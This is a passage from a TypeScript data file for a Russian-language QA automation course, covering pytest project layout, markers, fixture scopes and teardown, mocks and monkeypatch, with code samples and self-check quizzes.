import type { Course } from './types';

export const qaAutomationCourse: Course = {
  slug: 'qa-automation',
  title: 'QA Automation',
  subtitle: 'Pytest, Playwright, API, SQL, нагрузка, безопасность и мобильное тестирование',
  description:
    'Курс для тех, кто уже умеет тестировать руками и хочет автоматизировать. Разберём pytest углублённо (фикстуры, mock, схемы), Playwright (локаторы, trace viewer, API-клиент, перехват сети, CI), SQL для проверки данных, нагрузочное тестирование с Locust и метриками, безопасность (OWASP, SQLi, XSS, IDOR, CSRF, Burp/ZAP), мобильное тестирование и accessibility. Каждая тема — с практикой.',
  level: 'Средний',
  tags: ['QA', 'Автоматизация', 'Playwright', 'pytest', 'Безопасность'],
  accent: '#0e9f6e',
  icon: 'qa-automation',
  outcomes: [
    'Писать автотесты на pytest: фикстуры, mock, параметризация, схемы ответа',
    'Автоматизировать UI через Playwright: локаторы, ожидания, Page Object, trace viewer',
    'Комбинировать UI- и API-тесты, перехватывать сеть, запускать параллельно',
    'Проверять данные через SQL: дубли, «сироты», сверка UI и БД',
    'Проводить нагрузочные тесты: RPS, latency, p95/p99, Little\'s Law, Locust',
    'Проверять безопасность: OWASP Top 10, IDOR, SQLi, XSS, CSRF, Burp Suite и ZAP',
    'Тестировать мобильные приложения: эмуляторы, logcat, матрица устройств, Appium',
    'Проверять доступность: WCAG, axe, скринридеры',
  ],
  requirements: [
    'Пройден курс «QA: основы» (или опыт ручного тестирования)',
    'Базовый Python (переменные, функции, списки, словари)',
    'Понимание HTTP: методы, коды, заголовки',
  ],
  modules: [
    // ─────────────────────────────────────────────
    // m1 — pytest углублённо (было qa-m6)
    // ─────────────────────────────────────────────
    {
      id: 'qa-a-m1',
      title: 'Автотесты: pytest углублённо',
      lessons: [
        {
          id: 'qa-l17',
          title: 'Структура проекта и запуск',
          minutes: 20,
          steps: [
            {
              id: 'qa-l17-s1',
              title: 'Как организовать автотесты',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Хороший автотест-проект — это не один файл `test.py`. Это структура, где тесты отделены от кода приложения и от тестовых данных.',
                },
                {
                  type: 'code',
                  lang: 'text',
                  caption: 'Типичная структура',
                  code: 'project/\n├── src/                    ← код приложения\n│   └── cart.py\n├── tests/                  ← автотесты\n│   ├── unit/\n│   │   └── test_cart.py\n│   ├── integration/\n│   │   └── test_api.py\n│   ├── conftest.py         ← общие фикстуры\n│   └── data/               ← тестовые данные (JSON, fixtures)\n├── pytest.ini              ← конфиг\n└── requirements.txt',
                },
                {
                  type: 'list',
                  items: [
                    'Файлы тестов: test_*.py или *_test.py — иначе pytest их не найдёт',
                    'Функции: def test_xxx() — только так',
                    'conftest.py — фикстуры, доступные всем тестам в папке и ниже',
                    'pytest.ini — настройки: пути, маркеры, минимальное покрытие',
                  ],
                },
                {
                  type: 'p',
                  text: 'Границы проекта задаёт rootdir: pytest ищет конфиг вверх по дереву от тестового файла и берёт каталог с первым найденным. От rootdir зависят имена тестов в отчёте, пути артефактов и импорт модулей. Запускайте `python -m pytest` из корня: этот способ добавляет текущий каталог в `sys.path`, тогда как голый `pytest` — нет, и импорт `src.cart` может неожиданно упасть.',
                },
                {
                  type: 'p',
                  text: 'Если тесты оформлены пакетом (`__init__.py` в `tests/`), импорты становятся предсказуемыми: `from tests.factories import make_user`. Для src-layout путь к коду задаётся явно через `pythonpath = src` (pytest 7+), иначе придётся полагаться на `PYTHONPATH` и `pip install -e .`.',
                },
                {
                  type: 'code',
                  caption: 'pyproject.toml: единый конфиг вместо pytest.ini',
                  lang: 'text',
                  code: '[tool.pytest.ini_options]\nminversion = \'7.0\'\ntestpaths = [\'tests\']\npythonpath = [\'src\']\npython_files = [\'test_*.py\', \'*_test.py\']\npython_classes = [\'Test*\']\npython_functions = [\'test_*\']\naddopts = \'-ra --strict-markers --strict-config\'',
                },
                {
                  type: 'table',
                  caption: 'Что где лежит',
                  head: ['Каталог', 'Содержимое', 'Чего там быть не должно'],
                  rows: [
                    ['tests/unit', 'чистые функции, без сети и БД', 'импорты тяжёлых сервисов'],
                    ['tests/integration', 'БД, HTTP к локальному стеку', 'клики по браузеру'],
                    ['tests/e2e', 'сценарии через реальный UI', 'юнит-детали реализации'],
                    ['tests/data', 'JSON/CSV-файлы для параметризации', 'секреты и пароли'],
                    ['tests/helpers', 'фабрики данных, утилиты', 'сами тесты'],
                  ],
                },
              ],
            },
            {
              id: 'qa-l17-s2',
              title: 'Конфигурация и маркеры',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'ini',
                  caption: 'pytest.ini',
                  code: '[pytest]\ntestpaths = tests\naddopts = -v --strict-markers\nmarkers =\n    slow: долгие тесты\n    integration: требуют внешних сервисов\n    smoke: дымовые проверки',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Полезные команды запуска',
                  code: 'pytest                          # все тесты\npytest tests/unit                # только unit\npytest -k "cart"                # все тесты, где в имени есть cart\npytest -m "not slow"            # без медленных\npytest -x                        # останов на первом падении\npytest --lf                      # только упавшие в прошлый раз\npytest --ff                      # сначала падавшие, потом остальные\npytest --co                      # только список тестов, без запуска',
                },
                {
                  type: 'note',
                  text: '--strict-markers заставляет pytest ругаться на неизвестные маркеры. Это защита от опечаток: @pytest.mark.slwo (slwo) не «молча пройдёт», а упадёт с ошибкой.',
                },
                {
                  type: 'p',
                  text: 'Один проект — один конфиг. pytest читает только первый найденный файл в порядке приоритета: `pytest.ini` → `pyproject.toml` (секция `[tool.pytest.ini_options]`) → `tox.ini` → `setup.cfg`. Если завести и `pytest.ini`, и секцию в `pyproject.toml`, вторая молча игнорируется — типичная причина «маркеры не применились, настройки не те».',
                },
                {
                  type: 'p',
                  text: '`addopts` — те же флаги, что в командной строке, но включённые всегда. Держите там только общее для всех: `-ra`, `--strict-markers`, `--strict-config`. Локальные привычки (`-x`, `-s`, `--pdb`) не зашивайте: они мешают CI и коллегам. Точечно переопределить — переменной `PYTEST_ADDOPTS`, она подмешивается к `addopts`.',
                },
                {
                  type: 'code',
                  caption: 'Переопределение без правки конфига',
                  lang: 'bash',
                  code: 'PYTEST_ADDOPTS=\'-q -x\' pytest tests/unit\npytest -p no:cacheprovider          # отключить .pytest_cache\npytest --strict-config             # падать на неизвестных опциях\npytest --durations=10              # топ медленных тестов\npytest -q --tb=short               # компактный лог для CI',
                },
                {
                  type: 'table',
                  caption: 'Флаги ежедневного запуска',
                  head: ['Флаг', 'Что делает'],
                  rows: [
                    ['-q', 'краткий вывод: одна строка на тест'],
                    ['-ra', 'итог по skip/xfail с причинами'],
                    ['--maxfail=1', 'остановиться после первого падения'],
                    ['--tb=short', 'короткий traceback в логе CI'],
                    ['--co -q', 'собрать список тестов, не запуская'],
                    ['--lf --ff', 'только упавшие / сначала упавшие'],
                  ],
                },
              ],
            },
            {
              id: 'qa-l17-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'fill',
                question: 'Какой файл pytest загружает автоматически для общих фикстур в директории?',
                accepted: ['conftest.py', 'conftest'],
                placeholder: 'имя файла',
                hint: 'conftest.…',
                explanation:
                  'conftest.py — специальный файл pytest. Он загружается автоматически, а фикстуры и хуки из него доступны всем тестам в той же директории и ниже. Импортировать его не нужно.',
              },
            },
            {
              id: 'qa-l17-s4',
              title: 'Маркеры: группировка и фильтрация',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Маркеры позволяют помечать тесты и запускать только нужные группы. Это критично, когда тестов много: smoke на каждый PR, полный набор — ночью.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Использование маркеров',
                  code: 'import pytest\n\n@pytest.mark.smoke\ndef test_login(): ...\n\n@pytest.mark.slow\n@pytest.mark.integration\ndef test_full_flow(): ...',
                },
                {
                  type: 'list',
                  items: [
                    '@pytest.mark.slow — долгие тесты, исключаются на PR (pytest -m "not slow")',
                    '@pytest.mark.smoke — быстрые критичные тесты, гоняются первыми',
                    '@pytest.mark.integration — требуют внешних сервисов (БД, API)',
                    'Маркеры нужно объявлять в pytest.ini (markers = ...), иначе --strict-markers упадёт',
                  ],
                },
                {
                  type: 'note',
                  text: 'Не злоупотребляйте маркерами. Если тест помечен как slow, но идёт 2 секунды — это ложь, которая путает команду. Маркер должен отражать реальное поведение.',
                },
                {
                  type: 'p',
                  text: 'Маркер вешается на функцию, класс или весь модуль. Для модуля и класса используют переменную `pytestmark` — так новый тест не забудут пометить. Маркер модуля действует на все вложенные тесты, маркеры складываются: тест может быть одновременно `smoke` и `integration`. Имя маркера — часть контракта команды: переименование ломает CI-скрипты и документацию, поэтому новые маркеры добавляйте, а старые оставляйте как алиасы до полной миграции. Это дешевле, чем чинить упавшие пайплайны после переименования.',
                },
                {
                  type: 'code',
                  caption: 'Маркеры на трёх уровнях',
                  lang: 'python',
                  code: 'import pytest\n\npytestmark = pytest.mark.integration\n\n@pytest.mark.smoke\nclass TestCheckout:\n    @pytest.mark.parametrize(\'qty\', [1, 3], ids=[\'one\', \'three\'])\n    def test_total(self, qty):\n        ...\n\n@pytest.mark.skipif(sys.platform == \'win32\', reason=\'только POSIX\')\ndef test_permissions(): ...',
                },
                {
                  type: 'p',
                  text: '`-m` принимает булево выражение из имён маркеров: `smoke`, `smoke and not slow`, `integration or e2e`, `not (slow or flaky)`. Скобки, `and`, `or`, `not` работают как в Python. Список зарегистрированных маркеров и их описаний печатает `pytest --markers` — он же подсказывает опечатки при `--strict-markers`.',
                },
                {
                  type: 'table',
                  caption: 'Выражения для -m',
                  head: ['Выражение', 'Что запустится'],
                  rows: [
                    ['-m smoke', 'только smoke'],
                    ['-m \'smoke and not slow\'', 'smoke, кроме slow'],
                    ['-m \'integration or e2e\'', 'любой из двух'],
                    ['-m \'not (slow or integration)\'', 'быстрые unit-тесты'],
                    ['-k \'login and not admin\'', 'фильтр по именам, не по маркерам'],
                  ],
                },
              ],
            },
            {
              id: 'qa-l17-s5',
              title: 'Проверь себя: команды и маркеры',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте команду pytest и её действие',
                pairs: [
                  { left: 'pytest -k "cart"', right: 'Запустить тесты, в имени которых есть «cart»' },
                  { left: 'pytest -m "not slow"', right: 'Пропустить тесты с маркером slow' },
                  { left: 'pytest --lf', right: 'Запустить только тесты, упавшие в прошлый раз' },
                  { left: 'pytest --co', right: 'Показать список тестов без запуска' },
                ],
                explanation:
                  '-k фильтрует по имени, -m — по маркеру, --lf — «last failed», --co — «collect only». Эти четыре команды покрывают 80% ежедневной работы с pytest.',
              },
            },
          ],
        },
        {
          id: 'qa-l18',
          title: 'Фикстуры: области видимости и yield',
          minutes: 25,
          steps: [
            {
              id: 'qa-l18-s1',
              title: 'Уровни фикстур',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Фикстура может создаваться для каждого теста, для модуля, для всей сессии — это называется scope. Правильный scope экономит секунды и минуты: подключение к БД не надо пересоздавать на каждый тест.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Фикстуры с разными scope',
                  code: 'import pytest\n\n@pytest.fixture(scope="function")   # по умолчанию\ndef fresh_user():\n    return {"name": "test", "balance": 100}\n\n@pytest.fixture(scope="module")\ndef db_connection():\n    conn = connect_to_test_db()\n    yield conn\n    conn.close()\n\n@pytest.fixture(scope="session")\ndef api_client():\n    return HttpClient(base_url="https://test.example.com")',
                },
                {
                  type: 'table',
                  caption: 'Scope фикстур',
                  head: ['Scope', 'Когда создаётся', 'Когда уничтожается'],
                  rows: [
                    ['function', 'Перед каждым тестом', 'После каждого теста'],
                    ['class', 'Перед классом тестов', 'После класса'],
                    ['module', 'Перед модулем', 'После модуля'],
                    ['session', 'Перед всей сессией', 'После всей сессии'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Scope образует иерархию: session → package → module → class → function. Фикстура может запросить только фикстуру своего или более широкого scope. `session`-фикстура не имеет права зависеть от `function` — pytest упадёт с `ScopeMismatch` ещё на этапе сборки, а не в рантайме, что удобно: ошибка видна сразу.',
                },
                {
                  type: 'code',
                  caption: 'Допустимые и недопустимые зависимости',
                  lang: 'python',
                  code: '@pytest.fixture(scope=\'session\')\ndef engine(): ...\n\n@pytest.fixture(scope=\'module\')\ndef schema(engine): ...      # шире нельзя, уже можно\n\n@pytest.fixture\ndef user(schema): ...        # function -> module: ок\n\n# @pytest.fixture(scope=\'session\')\n# def bad(user): ...         # ScopeMismatch: session -> function',
                },
                {
                  type: 'p',
                  text: 'Изоляция и скорость — обратная зависимость: чем шире scope, тем быстрее прогон и тем выше шанс, что тест увидит чужое состояние. Практическое правило: соединения, браузер, справочники — `session`; схема БД и очистка таблиц — `module`/`function`; всё, что мутирует данные, — `function`. При сомнении начинайте с `function`: сузить scope позже проще, чем отлаживать состояние, протёкшее из другого теста.',
                },
                {
                  type: 'table',
                  caption: 'Выбор scope',
                  head: ['Scope', 'Изоляция', 'Когда выбирать'],
                  rows: [
                    ['function', 'максимальная', 'мутирующие данные, временные файлы'],
                    ['class', 'средняя', 'общий setup для группы методов'],
                    ['module', 'средняя', 'схема БД, тяжёлый импорт'],
                    ['package', 'низкая', 'общий клиент для пакета тестов'],
                    ['session', 'минимальная', 'browser, engine, токен сервиса'],
                  ],
                },
              ],
            },
            {
              id: 'qa-l18-s2',
              title: 'yield и автоочистка',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Фикстура с yield — это «до / после». Код до yield — setup, после yield — teardown. Гарантируется, что teardown выполнится, даже если тест упал.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Типичный паттерн',
                  code: '@pytest.fixture\ndef temp_file(tmp_path):\n    f = tmp_path / "data.txt"\n    f.write_text("initial")\n    yield f          # тест получает объект f\n    if f.exists():\n        f.unlink()   # cleanup выполнится всегда',
                },
                {
                  type: 'note',
                  text: 'Не оставляйте фикстуру без teardown, если она создаёт ресурсы (подключения, файлы, записи в БД). Это приводит к «загрязнению» состояния между тестами — самая частая причина флакающих тестов.',
                },
                {
                  type: 'p',
                  text: 'Teardown выполняется в обратном порядке относительно setup (LIFO): последняя созданная фикстура убирается первой. Это важно, когда ресурсы зависят друг от друга — соединение должно закрыться после того, как через него удалены созданные тестом данные.',
                },
                {
                  type: 'code',
                  caption: 'Порядок очистки и несколько finalizer\'ов',
                  lang: 'python',
                  code: '@pytest.fixture\ndef order(db):\n    row = db.insert(\'orders\', {})\n    yield row\n    db.delete(\'orders\', row[\'id\'])   # раньше, чем закроется db\n\n@pytest.fixture\ndef streams(request):\n    a = open(\'a.txt\', \'w\')\n    request.addfinalizer(a.close)\n    b = open(\'b.txt\', \'w\')\n    request.addfinalizer(b.close)    # закроется первым\n    return a, b',
                },
                {
                  type: 'p',
                  text: '`yield` в фикстуре должен быть ровно один: второй превращает фикстуру в генератор, который pytest не сможет корректно завершить. Если cleanup-шагов несколько и каждый может упасть отдельно, `request.addfinalizer` надёжнее: finalizer\'ы вызываются в обратном порядке, даже если тест упал.',
                },
                {
                  type: 'list',
                  items: [
                    'не глотайте исключения в teardown: pytest покажет их как ошибку фикстуры — так и должно быть',
                    'cleanup должен быть идемпотентным: тест мог упасть до создания ресурса',
                    'не ставьте assert в teardown — падение очистки маскирует исходный баг',
                    'время teardown видно в --durations, если очистка стала тормозом прогона',
                    'yield без try/finally опасен только при аварийном pytest.exit; в обычных тестах teardown гарантирован',
                  ],
                },
              ],
            },
            {
              id: 'qa-l18-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Какой scope выбрать для подключения к тестовой БД, если все тесты работают с ней?',
                options: [
                  { id: 'a', text: 'function — пересоздавать на каждый тест' },
                  { id: 'b', text: 'session — одно подключение на весь прогон' },
                  { id: 'c', text: 'Без scope — по умолчанию' },
                  { id: 'd', text: 'Не имеет значения' },
                ],
                correct: ['b'],
                explanation:
                  'Подключение к БД дорогое. session создаст его один раз на весь прогон и закроет в конце. Исключение — если тесты меняют данные и изолированное подключение нужно для чистоты.',
              },
            },
            {
              id: 'qa-l18-s4',
              title: 'autouse и зависимости между фикстурами',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Фикстура может зависеть от другой фикстуры — просто укажите её в параметрах. А `autouse=True` заставляет фикстуру срабатывать автоматически, без явного упоминания в тесте. Это удобно для «фоновых» сбросов, но злоупотребление скрывает зависимости.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Зависимость между фикстурами + autouse',
                  code: 'import pytest\n\n@pytest.fixture(scope="session")\ndef db():\n    conn = connect("test_db")\n    yield conn\n    conn.close()\n\n@pytest.fixture\ndef client(db):                       # ← зависит от db\n    return Client(db_connection=db)\n\n@pytest.fixture(autouse=True)         # ← срабатывает до каждого теста\ndef reset_cache():\n    cache.clear()\n    yield\n    cache.clear()',
                },
                {
                  type: 'list',
                  items: [
                    'Фикстура принимает другие фикстуры как аргументы — pytest разрешит зависимости в правильном порядке',
                    'autouse=True — фикстура выполняется автоматически, без упоминания в тесте',
                    'autouse оправдан для фоновых «сбросов» (кэш, временные файлы, БД)',
                    'Если фикстура нужна только одному тесту — передавайте явно, не через autouse',
                  ],
                },
                {
                  type: 'note',
                  text: 'Не ставьте autouse на всё подряд. Если тест «сам не знает», от каких фикстур зависит, — отладка превращается в гадание. autouse — для действительно глобального (reset кэша, сброс БД), а не для удобства.',
                },
                {
                  type: 'p',
                  text: 'Порядок вызова фикстур определяется графом зависимостей, а не алфавитом и не порядком в файле: pytest топологически сортирует их и кэширует результат в пределах scope. Две фикстуры без общей зависимости могут выполниться в любом порядке — не полагайтесь на него при проектировании.',
                },
                {
                  type: 'p',
                  text: '`@pytest.mark.usefixtures(\'name\')` включает фикстуру, когда её значение не нужно в теле теста: авторизация, прогрев кэша, запись в лог. Это явная альтернатива `autouse` — зависимость видна в маркере, а не спрятана в conftest, и её можно найти поиском по имени.',
                },
                {
                  type: 'code',
                  caption: 'usefixtures, dynamic fixture и indirect-параметризация',
                  lang: 'python',
                  code: '@pytest.mark.usefixtures(\'reset_db\')\ndef test_login(): ...\n\n@pytest.fixture\ndef user(request):\n    role = getattr(request, \'param\', \'viewer\')\n    return make_user(role)\n\n@pytest.mark.parametrize(\'user\', [\'admin\', \'viewer\'], indirect=True)\ndef test_permissions(user): ...\n\ndef test_dynamic(request):\n    client = request.getfixturevalue(\'api_client\')',
                },
                {
                  type: 'list',
                  items: [
                    'autouse=True + scope=\'session\' — самый опасный дуэт: один тест меняет глобальное состояние для всех',
                    'request.getfixturevalue() получает фикстуру динамически, но ломает статический анализ зависимостей',
                    'параметризованная фикстура (params=[...]) гоняет каждый использующий её тест по всем вариантам',
                    'indirect=True передаёт параметр в фикстуру, а не в тест: удобно для ролей, окружений, браузеров',
                    'не смешивайте autouse и явные зависимости в одном тесте — порядок станет неочевидным',
                  ],
                },
              ],
            },
            {
              id: 'qa-l18-s5',
              title: 'Проверь себя: типичные ошибки',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте ошибку в фикстуре и её последствие',
                pairs: [
                  { left: 'Фикстура без teardown (нет yield)', right: 'Ресурсы остаются: подключения, файлы, записи в БД' },
                  { left: 'scope="function" для дорогой БД', right: 'Тесты идут медленно: подключение пересоздаётся каждый раз' },
                  { left: 'autouse=True на всё подряд', right: 'Скрытые зависимости, тест сложно отладить' },
                  { left: 'Общая фикстура-пользователь на всех', right: 'Флаки: тесты мешают друг другу' },
                ],
                explanation:
                  'Забытый teardown — «загрязнение». Дорогая фикстура с function — медленно. autouse на всё — скрытые зависимости. Общие данные — гонки. Четыре классические проблемы фикстур, на которых спотыкаются при параллельном запуске.',
              },
            },
          ],
        },
        {
          id: 'qa-l19',
          title: 'Mock и patch: изолируем зависимости',
          minutes: 25,
          steps: [
            {
              id: 'qa-l19-s1',
              title: 'Зачем нужны моки',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Unit-тест должен проверять одну функцию, а не весь мир вокруг неё. Если функция ходит в БД, дёргает API и читает файлы — это уже интеграционный тест. Моки позволяют изолировать: подменить внешнюю зависимость «заглушкой».',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Без мока — тест зависит от сети',
                  code: 'def get_user_name(user_id):\n    r = requests.get(f"https://api.example.com/users/{user_id}")\n    return r.json()["name"]\n\n# Тест: реальный HTTP-запрос, зависит от сети и состояния API',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'С моком — изолированно и быстро',
                  code: 'from unittest.mock import patch, MagicMock\n\ndef test_get_user_name():\n    with patch("requests.get") as mock_get:\n        mock_get.return_value.json.return_value = {"name": "Анна"}\n        assert get_user_name(1) == "Анна"\n        mock_get.assert_called_once_with("https://api.example.com/users/1")',
                },
                {
                  type: 'p',
                  text: 'Ключевое правило `patch`: патчить надо там, где имя ищется, а не там, где определено. Если модуль `myapp.services` сделал `from myapp.http import get`, он уже держит ссылку на исходную функцию — подмена `myapp.http.get` на него не повлияет. Правильная цель в этом случае — `myapp.services.get`.',
                },
                {
                  type: 'code',
                  caption: 'patch с side_effect и проверкой числа попыток',
                  lang: 'python',
                  code: 'from unittest.mock import patch\n\ndef test_retry():\n    with patch(\'myapp.services.get\') as get:\n        get.side_effect = [TimeoutError, {\'ok\': True}]\n        assert fetch_with_retry() == {\'ok\': True}\n        assert get.call_count == 2\n\ndef test_calls_real_endpoint(monkeypatch):\n    monkeypatch.setattr(\'myapp.services.BASE_URL\', \'http://test\')',
                },
                {
                  type: 'p',
                  text: '`MagicMock` сам создаёт вложенные атрибуты, `Mock` — нет; для `async def` нужен `AsyncMock`, иначе `await` на обычном моке упадёт с `TypeError`. `spec=`/`autospec=True` ограничивают мок реальным интерфейсом: обращение к несуществующему методу падает сразу, а не порождает новый мок и зелёный тест с опечаткой.',
                },
                {
                  type: 'table',
                  caption: 'Чем подменять',
                  head: ['Инструмент', 'Когда'],
                  rows: [
                    ['Mock', 'простой вызов без вложенных атрибутов'],
                    ['MagicMock', 'цепочки вида client.get().json()'],
                    ['AsyncMock', 'async def зависимости'],
                    ['patch.object', 'атрибут уже импортированного объекта'],
                    ['patch.dict', 'временно изменить словарь или os.environ'],
                    ['create_autospec', 'мок строго по сигнатуре реальной функции'],
                  ],
                },
              ],
            },
            {
              id: 'qa-l19-s2',
              title: 'Правила хорошего мока',
              type: 'theory',
              blocks: [
                {
                  type: 'list',
                  items: [
                    'Мокайте то, что НЕ ваше: HTTP, БД, файлы, часы. Свой код — тестируйте по-настоящему.',
                    'Проверяйте вызовы: assert_called_once_with — тест докажет, что зависимость дёрнули правильно.',
                    'Мок должен повторять контракт реального объекта — иначе тест зелёный, а в проде падает.',
                    'Не мокайте всё подряд. Если зависимостей слишком много — это сигнал, что код плохо спроектирован.',
                    'Используйте pytest-mock (mocker) или unittest.mock. monkeypatch — для подмены переменных/атрибутов.',
                  ],
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'С pytest-mock — короче',
                  code: 'def test_send_email(mocker):\n    mock = mocker.patch("myapp.email.smtp_send")\n    send_welcome("user@example.com")\n    mock.assert_called_once()\n    args, kwargs = mock.call_args\n    assert args[0] == "user@example.com"',
                },
                {
                  type: 'p',
                  text: 'Хороший мок отвечает на два вопроса: «что вернули» и «как вызвали». Второй важнее: тест, проверяющий только `return_value`, зеленеет, даже если зависимость дёрнули с неверным ID или дважды. `assert_called_once_with` фиксирует и факт вызова, и аргументы.',
                },
                {
                  type: 'code',
                  caption: 'Проверка аргументов через mocker',
                  lang: 'python',
                  code: 'def test_notify(mocker):\n    send = mocker.patch(\'myapp.notify.smtp_send\', autospec=True)\n    notify_user(\'a@b.c\', \'Hi\')\n    send.assert_called_once()\n    args, kwargs = send.call_args\n    assert args[0] == \'a@b.c\'\n    send.assert_has_calls([mocker.call(\'a@b.c\', \'Hi\')])',
                },
                {
                  type: 'table',
                  caption: 'Что именно проверяет assert',
                  head: ['Проверка', 'Смысл'],
                  rows: [
                    ['assert_called()', 'вызов был хотя бы раз'],
                    ['assert_called_once_with(x)', 'ровно один вызов с аргументами x'],
                    ['assert_any_call(x)', 'был вызов с x среди прочих'],
                    ['assert_has_calls([...])', 'последовательность вызовов'],
                    ['assert_not_called()', 'вызова не было'],
                    ['call_args / call_args_list', 'аргументы последнего / всех вызовов'],
                    ['mock_calls', 'все вызовы, включая вложенные атрибуты'],
                  ],
                },
                {
                  type: 'p',
                  text: '`pytest-mock` даёт фикстуру `mocker`, которая откатывает все патчи после теста — даже упавшего. Это надёжнее ручного `with patch(...)`: забытый `stop()` протекает в следующие тесты и рождает «магические» падения, зависящие от порядка запуска. Правило: один тест — один инструмент, `mocker` или `monkeypatch`, но не оба сразу без причины.',
                },
              ],
            },
            {
              id: 'qa-l19-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Что из перечисленного стоит мокать в unit-тестах?',
                options: [
                  { id: 'a', text: 'HTTP-запросы к внешнему API' },
                  { id: 'b', text: 'Свою функцию, которая складывает два числа' },
                  { id: 'c', text: 'Подключение к БД' },
                  { id: 'd', text: 'Текущее время — для детерминизма' },
                ],
                correct: ['a', 'c', 'd'],
                explanation:
                  'Свою функцию «a + b» мокать бессмысленно: вы её и тестируете. Всё внешнее и недетерминированное (сеть, БД, время) — под замену.',
              },
            },
            {
              id: 'qa-l19-s4',
              title: 'monkeypatch: подмена без mock',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'pytest даёт встроенную фикстуру `monkeypatch` для точечной подмены переменных, атрибутов, переменных окружения. Она проще, чем `patch`, и не требует `with` — подмена откатывается автоматически после теста.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'monkeypatch: три частых сценария',
                  code: 'import os\nfrom datetime import datetime\n\ndef test_config(monkeypatch):\n    # 1. Переменная окружения\n    monkeypatch.setenv("APP_ENV", "test")\n    assert os.environ["APP_ENV"] == "test"\n\n    # 2. Атрибут модуля / класса\n    monkeypatch.setattr("myapp.config.DEBUG", True)\n\n    # 3. Подмена функции целиком\n    monkeypatch.setattr("myapp.utils.get_now", lambda: datetime(2025, 1, 1))',
                },
                {
                  type: 'list',
                  items: [
                    'setenv / delenv — переменные окружения',
                    'setattr / delattr — атрибуты объектов и модулей',
                    'setitem / delitem — элементы словаря',
                    'Автоматический откат после теста (в отличие от прямого присваивания)',
                    'Проще, чем patch, когда нужно подменить одну переменную, а не вызвать зависимость',
                  ],
                },
                {
                  type: 'note',
                  text: 'Правило выбора: `monkeypatch` — для подмены данных/атрибутов/окружения; `unittest.mock.patch` / `mocker` — когда нужно проверить, что зависимость была вызвана (assert_called_with). Не смешивайте в одном тесте, если можно обойтись одним инструментом.',
                },
                {
                  type: 'p',
                  text: '`monkeypatch` — не мок, а аккуратная подмена состояния: он не считает вызовы, зато откатывает всё автоматически. Область действия — один тест; для нескольких подмен сразу есть контекстный менеджер `monkeypatch.context()`, который откатывает изменения при выходе из блока.',
                },
                {
                  type: 'code',
                  caption: 'Контекст, cwd и sys.path',
                  lang: 'python',
                  code: 'def test_paths(monkeypatch, tmp_path):\n    with monkeypatch.context() as mp:\n        mp.chdir(tmp_path)\n        mp.syspath_prepend(str(tmp_path))\n        mp.setattr(\'myapp.config.DEBUG\', True)\n        assert Path.cwd() == tmp_path\n    # здесь cwd, sys.path и DEBUG уже прежние\n\ndef test_env(monkeypatch):\n    monkeypatch.delenv(\'CI\', raising=False)\n    monkeypatch.setenv(\'APP_ENV\', \'test\')',
                },
                {
                  type: 'p',
                  text: 'Строковая форма `monkeypatch.setattr(\'pkg.mod.ATTR\', value)` разрешается при вызове и требует импортируемого модуля. Для локального объекта надёжнее передать сам объект: `monkeypatch.setattr(config, \'DEBUG\', True)`. Если атрибута может не быть, укажите `raising=False`, иначе получите `AttributeError`.',
                },
                {
                  type: 'list',
                  items: [
                    'setenv / delenv — переменные окружения, восстанавливаются автоматически',
                    'setattr / delattr — атрибуты объектов, классов и модулей',
                    'setitem / delitem — словари, в том числе os.environ',
                    'chdir и syspath_prepend — рабочий каталог и путь импорта',
                    'undo() — откатить вручную до конца теста',
                    'не патчите встроенные типы (str, dict): это глобально и опасно',
                  ],
                },
              ],
            },
            {
              id: 'qa-l19-s5',
              title: 'Проверь себя: инструменты',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте инструмент и его назначение',
                pairs: [
                  { left: 'unittest.mock.patch', right: 'Подменить метод/функцию и проверить вызов' },
                  { left: 'mocker (pytest-mock)', right: 'Короткий синтаксис patch с автооткатом' },
                  { left: 'monkeypatch', right: 'Подменить атрибут/переменную окружения без mock' },
                  { left: 'assert_called_once_with', right: 'Проверить, что зависимость вызвана с нужными аргументами' },
                ],
                explanation:
                  'patch — базовый инструмент. mocker — обёртка для удобства. monkeypatch — для переменных/атрибутов. assert_called_* — проверка факта вызова. На собеседовании middle QA: «чем monkeypatch отличается от patch?» — «первый меняет атрибуты, второй — мокает вызов».',
              },
            },
          ],
        },
        {
          id: 'qa-l20',
          title: 'API-тесты: схема ответа',
          minutes: 25,
          steps: [
            {
              id: 'qa-l20-s1',
              title: 'Не только статус-код',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Проверить «200 OK» недостаточно. API-тест должен валидировать схему: какие поля, какие типы, какие обязательные. Изменение контракта без изменения кода — классический способ сломать клиентов.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Валидация через jsonschema',
